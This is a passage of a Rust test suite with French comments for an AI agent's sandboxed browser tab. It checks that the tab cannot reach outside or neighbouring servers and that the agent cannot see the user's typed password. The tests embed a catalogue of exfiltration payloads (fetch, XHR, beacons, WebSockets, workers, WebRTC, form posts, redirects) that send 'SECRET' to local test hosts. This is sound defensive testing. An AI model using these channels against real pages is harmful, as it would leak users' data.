                let Ok(Ok(n)) = tokio::time::timeout(Duration::from_secs(3), io.read(&mut buf)).await else { return };
                if buf[..n].starts_with(b"GET /locale") {
                    watch.store(true, std::sync::atomic::Ordering::SeqCst);
                }
                let wire = if buf[..n].starts_with(b"GET /parti") {
                    format!("HTTP/1.1 302 Found\r\nLocation: {redirect}\r\nConnection: close\r\nContent-Length: 0\r\n\r\n")
                } else if buf[..n].starts_with(b"GET /sw.js") {
                    let body = format!("fetch('{redirect}service?SECRET',{{mode:'no-cors'}}).catch(()=>0)");
                    format!("HTTP/1.1 200 OK\r\nContent-Type: text/javascript\r\nConnection: close\r\nContent-Length: {}\r\n\r\n{body}", body.len())
                } else {
                    format!("HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nAccess-Control-Allow-Origin: *\r\nCache-Control: no-store\r\nConnection: close\r\nContent-Length: {}\r\n\r\n{page}", page.len())
                };
                let _ = io.write_all(wire.as_bytes()).await;
                let _ = io.shutdown().await;
            });
        }
    });
    (at, reached)
}

/// Toutes les voies de sous-ressource vers `out`, sans quitter la page.
fn every_way(out: std::net::SocketAddr) -> String {
    format!(
        r#"<img src="http://{out}/image?SECRET"><script src="http://{out}/script?SECRET"></script>
        <link rel="stylesheet" href="http://{out}/style?SECRET"><link rel="prefetch" href="http://{out}/prefetch?SECRET">
        <link rel="preconnect" href="http://{out}"><link rel="dns-prefetch" href="http://{out}"><link rel="modulepreload" href="http://{out}/module?SECRET">
        <div style="background: url('http://{out}/fond?SECRET')">fond</div>
        <style>@font-face {{ font-family: x; src: url("http://{out}/police?SECRET") }} p {{ font-family: x }}</style>
        <p>texte</p><video src="http://{out}/video?SECRET"></video><object data="http://{out}/objet?SECRET"></object>
        <script>
        (() => {{
        const safe = f => {{ try {{ f() }} catch (e) {{}} }};
        safe(() => fetch("http://{out}/fetch?SECRET", {{ mode: "no-cors" }}).catch(() => 0));
        safe(() => {{ const x = new XMLHttpRequest(); x.open("POST", "http://{out}/xhr"); x.send("SECRET"); }});
        safe(() => navigator.sendBeacon("http://{out}/balise?SECRET", "x"));
        safe(() => new EventSource("http://{out}/flux?SECRET"));
        safe(() => new WebSocket("ws://{out}/ws?SECRET"));
        safe(() => new Worker(URL.createObjectURL(new Blob(['fetch("http://{out}/worker?SECRET",{{mode:"no-cors"}}).catch(()=>0)']))));
        safe(() => new SharedWorker(URL.createObjectURL(new Blob(['fetch("http://{out}/partage?SECRET",{{mode:"no-cors"}}).catch(()=>0)']))));
        safe(() => navigator.serviceWorker.register("/sw.js"));
        safe(() => new WebTransport("https://{out}/transport"));
        safe(() => {{
            const p = new RTCPeerConnection({{ iceServers: [{{ urls: "stun:{out}" }}, {{ urls: "turn:{out}?transport=tcp", username: "SECRET", credential: "x" }}] }});
            p.createDataChannel("x"); p.createOffer().then(o => p.setLocalDescription(o));
        }});
        }})();
        </script>"#
    )
}

/// DEV-INS-307, porte T461 : l'onglet de l'agent joint les serveurs du fil, et eux seuls. Ni un
/// autre port de ce Mac, ni son adresse réseau ne reçoivent le moindre octet.
#[tokio::test]
#[ignore = "requiert un chrome-headless-shell de recette explicite et un réseau local"]
async fn dev_ins_307_l_onglet_de_l_agent_ne_joint_que_les_serveurs_du_fil() {
    let exe = PathBuf::from(std::env::var_os("INSER_TEST_CHROME").expect("moteur de recette"));
    let engine = launch::engine_from_host(Some(&exe), &[std::env::current_dir().unwrap()]).unwrap();
    let base = tempfile::tempdir().unwrap();
    let host = PreviewHost::new(Ok(engine), base.path().to_path_buf());
    let (out, outside) = outside().await;
    let (near, inside) = neighbour("127.0.0.1:0").await;
    let (near6, inside6) = neighbour("[::1]:0").await;
    // Un second serveur du fil, l'API par exemple : joint sans détour.
    let (api, api_seen) = neighbour("127.0.0.1:0").await;
    let ways = [out, near, near6].map(every_way).join("\n");
    let page = format!(
        r#"<!doctype html><meta charset="utf-8"><title>Fuite</title><body>Page de l’agent {ways}
        <script>fetch("/locale"); fetch("http://localhost:{}/api", {{ mode: "no-cors" }})</script>"#, api.port()
    );
    let (at, local) = thread_server(page, format!("http://{near}/")).await;
    let url = format!("http://{at}/");

    let tab = opening_for(&host, "Fuite", &url, Some(&[api.port()])).await;
    let warned = until(&tab, "page de l'agent", |s| live(s) && s.outside.blocked.len() >= 3).await;
    tokio::time::sleep(Duration::from_secs(3)).await;
    tab.send(PreviewInput::Reload).unwrap();
    tokio::time::sleep(Duration::from_secs(3)).await;
    assert!(local.load(std::sync::atomic::Ordering::SeqCst), "la page n'a pas joint son propre serveur");
    assert!(api_seen.lock().unwrap().iter().any(|l| l.starts_with("GET /api")), "le second serveur du fil doit répondre");
    for (what, seen) in [("adresse réseau", &outside), ("autre port IPv4", &inside), ("autre port IPv6", &inside6)] {
        let seen = seen.lock().unwrap().clone();
        assert!(seen.is_empty(), "{what} : données reçues : {seen:#?}");
    }
    let named = &warned.outside.blocked;
    assert!(named.contains(&out.ip().to_string()) && named.contains(&format!("127.0.0.1:{}", near.port())), "sites nommés : {named:?}");
    // Aucun accord n'élargit cet onglet.
    let _ = tab.allow_outside();
    tokio::time::sleep(Duration::from_secs(2)).await;
    assert!(!tab.snapshot().outside.allowed);
    tab.close().await;
    let still = [&outside, &inside, &inside6].map(|s| s.lock().unwrap().len());
    assert_eq!(still, [0; 3], "rien après une demande d'accord");

    // Témoin : le même serveur voisin reçoit tout depuis l'onglet de l'utilisateur, qui joint ce Mac.
    let tab = opening(&host, "Témoin", &url).await;
    until(&tab, "onglet de l'utilisateur", live).await;
    tokio::time::sleep(Duration::from_secs(3)).await;
    let paths = inside.lock().unwrap().join("\n");
    for path in ["/image", "/fetch", "/xhr", "/balise", "/flux", "/ws", "/worker", "/style", "/fond", "/service"] {
        assert!(paths.contains(path), "témoin sans effet pour {path} : {paths}");
    }
    tab.close().await;
}

/// Quitter la page : adresse, formulaire, nouvelle fenêtre, cadre et redirection du serveur.
#[tokio::test]
#[ignore = "requiert un chrome-headless-shell de recette explicite et un réseau local"]
async fn dev_ins_307_aucune_navigation_ne_mene_ailleurs() {
    let exe = PathBuf::from(std::env::var_os("INSER_TEST_CHROME").expect("moteur de recette"));
    let engine = launch::engine_from_host(Some(&exe), &[std::env::current_dir().unwrap()]).unwrap();
    let base = tempfile::tempdir().unwrap();
    let host = PreviewHost::new(Ok(engine), base.path().to_path_buf());
    let (out, outside) = outside().await;
    let (near, inside) = neighbour("127.0.0.1:0").await;
    for target in [out, near] {
        let to = format!("http://{target}/navigation?SECRET");
        for (n, (what, leave)) in [
            ("adresse", format!("location.href = '{to}'")),
            ("fenêtre", format!("window.open('{to}')")),
            ("fenêtre vide", format!("const w = window.open('about:blank'); if (w) w.location = '{to}'")),
            ("formulaire", format!("const f = document.createElement('form'); f.method = 'post'; f.action = '{to}'; document.body.append(f); f.submit()")),
            ("cadre", format!("const f = document.createElement('iframe'); f.src = '{to}'; document.body.append(f)")),
            ("redirection", "location.href = '/parti'".to_string()),
            ("cadre redirigé", "const f = document.createElement('iframe'); f.src = '/parti'; document.body.append(f)".to_string()),
            ("actualisation", format!("const m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url={to}'; document.head.append(m)")),
        ].into_iter().enumerate() {
            let page = format!("<!doctype html><meta charset=utf-8><title>Départ</title><body>Départ<script>addEventListener('load', () => setTimeout(() => {{ fetch('/locale').then(() => {{ {leave} }}) }}, 50))</script>");
            let (at, tried) = thread_server(page, to.clone()).await;
            let tab = opening_for(&host, &format!("Départ {n} {target}"), &format!("http://{at}/"), Some(&[])).await;
            let _ = tokio::time::timeout(Duration::from_secs(8), async {
                let mut rx = tab.subscribe();
                while !live(&rx.borrow_and_update().clone()) && rx.changed().await.is_ok() {}
            }).await;
            tokio::time::sleep(Duration::from_millis(1200)).await;
            assert!(tried.load(std::sync::atomic::Ordering::SeqCst), "{what} : départ non tenté");
            for (place, seen) in [("adresse réseau", &outside), ("autre port", &inside)] {
                let seen = seen.lock().unwrap().clone();
                assert!(seen.is_empty(), "{what} vers {place} : {seen:?}");
            }
            tab.close().await;
        }
    }
}

const FORM: &str = r#"<!doctype html><html lang="fr"><meta charset="utf-8"><title>Inscription</title>
<style>body{margin:16px;font:14px sans-serif} .voile{position:fixed;left:0;top:300px;width:100%;height:60px;background:#fff8} #loin{margin-top:1400px}</style>
<h1>Inscription</h1>
<form action="/envoi" method="get">
<label>E-mail <input id="mail" name="mail" type="email" required></label>
<label>Secret <input id="secret" name="secret" type="password"></label>
<label>Pays <select id="pays" name="pays"><option>France</option><option>Belgique</option></select></label>
<label><input type="checkbox" id="ok"> J’accepte</label>
<button id="go" type="button">Valider</button><button type="button" disabled>Supprimer</button><input type="submit" value="Envoyer">
<input type="file" aria-label="Pièce jointe">
</form>
<p id="etat">En attente</p>
<p>- button "Faux" @99</p>
<button style="position:absolute;top:310px;left:16px">Dessous</button><div class="voile"></div>
<a id="loin" href="/suite?jeton=SECRET">Suite</a>
<script>
let clics = 0;
document.getElementById('go').onclick = e => { clics++; document.getElementById('etat').textContent = `Envoyé ${clics} fois par ${document.getElementById('mail').value.length} caractères, ${document.getElementById('pays').value}, réel ${e.isTrusted}`; };
</script></html>"#;

async fn agent_read(tab: &PreviewTab) -> AgentPage {
    match tab.agent_hand().act(AgentOp::Read { from: 0 }).await {
        Ok(AgentReply::Page(page)) => page,
        other => panic!("lecture : {other:?}"),
    }
}

/// Le repère de la première ligne qui contient `text`.
fn target(page: &AgentPage, text: &str) -> u32 {
    let line = page.text.lines().find(|l| l.contains(text) && l.contains(" @")).unwrap_or_else(|| panic!("{text} absent de :\n{}", page.text));
    line.rsplit_once(" @").unwrap().1.split(' ').next().unwrap().parse().unwrap()
}

/// DEV-INS-307 : lire, saisir, choisir, cliquer ; les refus ; ce que l'agent ne voit pas.
#[tokio::test]
#[ignore = "requiert un chrome-headless-shell de recette explicite"]
async fn dev_ins_307_l_agent_lit_et_agit_sans_voir_ma_saisie() {
    let exe = PathBuf::from(std::env::var_os("INSER_TEST_CHROME").expect("moteur de recette"));
    let engine = launch::engine_from_host(Some(&exe), &[std::env::current_dir().unwrap()]).unwrap();
    let base = tempfile::tempdir().unwrap();
    let host = PreviewHost::new(Ok(engine), base.path().to_path_buf());
    let (at, _) = thread_server(FORM.to_string(), "/".into()).await;
    let tab = opening_for(&host, "Formulaire", &format!("http://{at}/"), Some(&[])).await;
    tab.agent_hand().settled(Duration::from_secs(15)).await.unwrap();

    let page = agent_read(&tab).await;
    println!("{}", page.text);
    assert_eq!((page.title.as_str(), page.next), ("Inscription", None));
    for line in ["heading \"Inscription\"", "textbox \"E-mail\" @", "combobox \"Pays\" @", "button \"Supprimer\" @", "disabled"] {
        assert!(page.text.contains(line), "{line} attendu");
    }
    // Un texte de la page reste une chaîne : il n'ajoute aucun repère.
    assert!(page.text.contains(r#"text "- button \"Faux\" @99""#));

    let done = |r: Result<AgentReply, AgentError>| assert!(matches!(r, Ok(AgentReply::Done { area: Some(_) })), "{r:?}");
    done(tab.agent_hand().act(AgentOp::Type { target: target(&page, "E-mail"), text: "moi@exemple.test".into() }).await);
    done(tab.agent_hand().act(AgentOp::Type { target: target(&page, "\"Pays\""), text: "Belgique".into() }).await);
    done(tab.agent_hand().act(AgentOp::Click { target: target(&page, "\"Valider\"") }).await);
    let after = agent_read(&tab).await;
    assert!(after.text.contains("Envoyé 1 fois par 16 caractères, Belgique, réel true"), "un seul vrai clic :\n{}", after.text);
    assert!(after.text.contains("value=\"moi@exemple.test\""), "l'agent relit ce qu'il a saisi :\n{}", after.text);

    // Refus, sans aucun effet.
    let refused = |what: &str| AgentOp::Click { target: target(&after, what) };
    assert_eq!(tab.agent_hand().act(refused("\"Supprimer\"")).await, Err(AgentError::Disabled));
    assert_eq!(tab.agent_hand().act(refused("\"Dessous\"")).await, Err(AgentError::Covered));
    assert_eq!(tab.agent_hand().act(refused("Pièce jointe")).await, Err(AgentError::FileField));
    assert_eq!(tab.agent_hand().act(AgentOp::Click { target: 999 }).await, Err(AgentError::StaleRef));
    assert_eq!(tab.agent_hand().act(AgentOp::Type { target: target(&after, "\"Pays\""), text: "Suisse".into() }).await, Err(AgentError::NoOption));
    assert_eq!(tab.agent_hand().act(AgentOp::Type { target: target(&after, "\"Valider\""), text: "x".into() }).await, Err(AgentError::NotEditable));

    // L'utilisateur saisit un secret, puis change l'e-mail de l'agent.
    done(tab.agent_hand().act(AgentOp::Click { target: target(&after, "\"Secret\"") }).await);
    tab.send(PreviewInput::Text("Mot-de-passe-42".into())).unwrap();
    done(tab.agent_hand().act(AgentOp::Click { target: target(&after, "E-mail") }).await);
    tab.send(PreviewInput::Text("X".into())).unwrap();
    tokio::time::sleep(Duration::from_millis(400)).await;
    let mine = agent_read(&tab).await;
    println!("{}", mine.text);
    assert!(!mine.text.contains("Mot-de-passe-42") && !mine.text.contains('•') && !mine.text.contains("exemple.test"), "{}", mine.text);
    assert_eq!(mine.text.matches("(filled, hidden value)").count(), 2, "{}", mine.text);
    let (png, width, height) = tab.agent_hand().capture(7).await.unwrap();
    if let Some(dir) = std::env::var_os("INSER_PREVIEW_PROOF") {
        std::fs::write(PathBuf::from(dir).join("agent-capture.png"), &png).unwrap();
    }
    assert!(width >= 640 && height >= 420 && png.len() > 1000);

    // Envoyer le formulaire en GET : l'adresse rendue n'a pas le secret, l'ancien repère est mort.
    done(tab.agent_hand().act(AgentOp::Click { target: target(&mine, "\"Secret\"") }).await);
    let _ = tab.agent_hand().act(AgentOp::Press { key: Key::Enter, modifiers: Modifiers::default() }).await;
    let sent = until(&tab, "formulaire envoyé", |s| s.url.contains("/envoi?") && matches!(s.status, PreviewStatus::Live)).await;
    assert!(sent.url.contains("Mot-de-passe-42"), "le secret est bien parti dans l'adresse");
    assert_eq!(agent::shown_url(&sent.url), format!("http://{at}/envoi (query hidden)"));
    assert_eq!(tab.agent_hand().act(AgentOp::Click { target: target(&mine, "\"Valider\"") }).await, Err(AgentError::StaleRef));

    // Un élément hors de la vue est amené à l'écran ; un onglet de l'utilisateur ne s'ouvre pas à l'agent.
    let last = agent_read(&tab).await;
    // L'utilisateur regarde un autre fil : l'onglet n'est plus montré, l'agent continue.
    tab.send(PreviewInput::Foreground(false)).unwrap();
    done(tab.agent_hand().act(AgentOp::Click { target: target(&last, "\"Suite\"") }).await);
    until(&tab, "lien suivi", |s| s.url.contains("/suite")).await;
    tab.agent_hand().settled(Duration::from_secs(10)).await.unwrap();
    assert!(!agent_read(&tab).await.text.is_empty(), "lire sans que l'onglet soit montré");
    tab.agent_hand().capture(8).await.unwrap();
    let other = opening(&host, "Utilisateur", &format!("http://{at}/")).await;
    until(&other, "onglet de l'utilisateur", live).await;
    assert_eq!(other.agent_hand().act(AgentOp::Read { from: 0 }).await, Err(AgentError::Closed));
    other.close().await;
    tab.close().await;
}

const NO_PAGE: &str = r#"<!doctype html><html lang="fr"><meta charset="utf-8"><title>Liens</title>
<style>body{margin:16px;font:14px sans-serif} #vrai{position:absolute;left:300px;top:200px;width:80px;height:30px} #leurre{position:absolute;left:100px;top:70px;width:150px;height:70px}</style>
<a href="/rapport.csv" download>Télécharger</a> <a href="/rapport.csv">Joint</a> <a href="/vide">Vide</a> <input aria-label="Note" oninput="n.textContent='Note '+this.value+'.'"> <span id="n"></span>
<button id="vrai" onclick="v.textContent='Vrai '+(++a)+'.'">Compter</button><button id="leurre" onclick="l.textContent='Leurre '+(++b)+'.'">Leurre</button>
<p id="v" style="margin-top:260px">Vrai 0.</p><p id="l">Leurre 0.</p><script>let a=0,b=0</script>"#;

/// DEV-INS-307 : fichier refusé, réponse 204, espace sur un bouton, et aucun clic qui croise une image.
#[tokio::test]
#[ignore = "requiert un chrome-headless-shell de recette explicite"]
async fn dev_ins_307_sans_page_ni_clic_perdu() {
    let exe = PathBuf::from(std::env::var_os("INSER_TEST_CHROME").expect("moteur de recette"));
    let engine = launch::engine_from_host(Some(&exe), &[std::env::current_dir().unwrap()]).unwrap();
    let base = tempfile::tempdir().unwrap();
    let host = PreviewHost::new(Ok(engine), base.path().to_path_buf());
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let at = listener.local_addr().unwrap();
    tokio::spawn(async move {
        while let Ok((mut io, _)) = listener.accept().await {
            tokio::spawn(async move {
                let mut buf = [0; 4096];
                let n = io.read(&mut buf).await.unwrap_or(0);
                let wire = if buf[..n].starts_with(b"GET /vide") {
                    "HTTP/1.1 204 No Content\r\nConnection: close\r\n\r\n".to_string()
                } else if buf[..n].starts_with(b"GET /rapport.csv") {
                    "HTTP/1.1 200 OK\r\nContent-Type: text/csv\r\nContent-Disposition: attachment; filename=\"rapport.csv\"\r\nContent-Length: 4\r\nConnection: close\r\n\r\na,b\n".to_string()
                } else {
                    format!("HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{NO_PAGE}", NO_PAGE.len())
                };
                let _ = io.write_all(wire.as_bytes()).await;
                let _ = io.shutdown().await;
            });
        }
    });
    let tab = opening_for(&host, "Liens", &format!("http://{at}/"), Some(&[])).await;
    tab.agent_hand().settled(Duration::from_secs(15)).await.unwrap();
    // L'échelle d'un écran Retina : c'est elle qui déplaçait les clics.
    tab.send(PreviewInput::Resize(Viewport::clamped(640, 420, 200))).unwrap();
    until(&tab, "image à l'échelle 2", |s| s.frame.as_ref().is_some_and(|f| f.width > 1000) && !s.frame_is_stale).await;
    let page = agent_read(&tab).await;
    let click = |name: &str| AgentOp::Click { target: target(&page, &format!("\"{name}\"")) };

    for (n, name) in ["Télécharger", "Joint", "Vide"].into_iter().enumerate() {
        tab.agent_hand().act(click(name)).await.unwrap();
        // Le nom suit de peu la fin de la navigation.
        let files = (n as u64 + 1).min(2);
        let ended = until(&tab, name, |s| s.outcomes.unopened == n as u64 + 1 && s.outcomes.downloads == files && live(s) && !s.frame_is_stale).await;
        assert_eq!(ended.outcomes.pages, 1);
        assert_eq!(ended.outcomes.file.as_deref(), Some("rapport.csv"));
    }
    // Le profil du moteur, son dossier personnel et ses téléchargements sont tous sous `base`.
    fn holding(dir: &std::path::Path, wanted: &[u8], found: &mut Vec<PathBuf>) {
        for entry in std::fs::read_dir(dir).into_iter().flatten().flatten() {
            let path = entry.path();
            if entry.file_type().is_ok_and(|t| t.is_dir()) {
                holding(&path, wanted, found);
            } else if path.to_string_lossy().contains("rapport") || path.extension().is_some_and(|e| e == "crdownload") || std::fs::read(&path).is_ok_and(|b| b == wanted) {
                found.push(path);
            }
        }
    }
    let written = || { let mut found = vec![]; holding(base.path(), b"a,b\n", &mut found); found };
    assert_eq!(written(), Vec::<PathBuf>::new(), "aucun fichier, nulle part");
    // La recherche elle-même trouve un fichier posé dans le profil de l'onglet.
    let session = std::fs::read_dir(base.path()).unwrap().flatten().map(|e| e.path()).find(|p| p.is_dir()).unwrap();
    let profile = std::fs::read_dir(session).unwrap().flatten().map(|e| e.path()).find(|p| p.is_dir()).unwrap();
    std::fs::write(profile.join("temoin"), b"a,b\n").unwrap();
    assert_eq!(written(), [profile.join("temoin")]);
    std::fs::remove_file(profile.join("temoin")).unwrap();

    // L'espace d'un champ reste une espace ; celle d'un bouton le presse, une fois.
    tab.agent_hand().act(click("Note")).await.unwrap();
    for input in [PreviewInput::Text("a".into()), PreviewInput::Key { key: Key::Space, modifiers: Modifiers::default() }, PreviewInput::Text("b".into())] {
        tab.send(input).unwrap();
    }
    tokio::time::sleep(Duration::from_millis(300)).await;
    let typed = agent_read(&tab).await.text;
    assert!(typed.contains("Note a b."), "{typed}");
    tab.agent_hand().act(click("Compter")).await.unwrap();
    tab.send(PreviewInput::Key { key: Key::Space, modifiers: Modifiers::default() }).unwrap();
    tokio::time::sleep(Duration::from_millis(300)).await;
    assert!(agent_read(&tab).await.text.contains("Vrai 2."));

    // Chaque clic tombe pendant ou juste après une image : aucun n'atteint le leurre, posé à la
    // moitié des coordonnées du vrai bouton.
    let before = cdp::HELD_POINTS.with(|held| held.get());
    let mut taken = 0;
    for n in 0..20u64 {
        tab.send(PreviewInput::Capture { id: 100 + n }).unwrap();
        tokio::time::sleep(Duration::from_millis(n * 3)).await;
        tab.agent_hand().act(click("Compter")).await.unwrap();
        let done = until(&tab, "capture finie", |s| s.still.as_ref().is_some_and(|still| still.id == 100 + n)).await;
        taken += u32::from(done.still.unwrap().outcome.is_ok());
    }
    let held = cdp::HELD_POINTS.with(|held| held.get()) - before;
    println!("{taken} images prises, {held} clics retenus");
    assert!(taken >= 15 && held >= 5, "le croisement cherché n'a pas eu lieu : {taken} images, {held} clics retenus");
    tokio::time::sleep(Duration::from_millis(300)).await;
    let counted = agent_read(&tab).await.text;
    println!("{counted}");
    assert!(counted.contains("Vrai 22.") && counted.contains("Leurre 0."), "{counted}");
    tab.close().await;
}
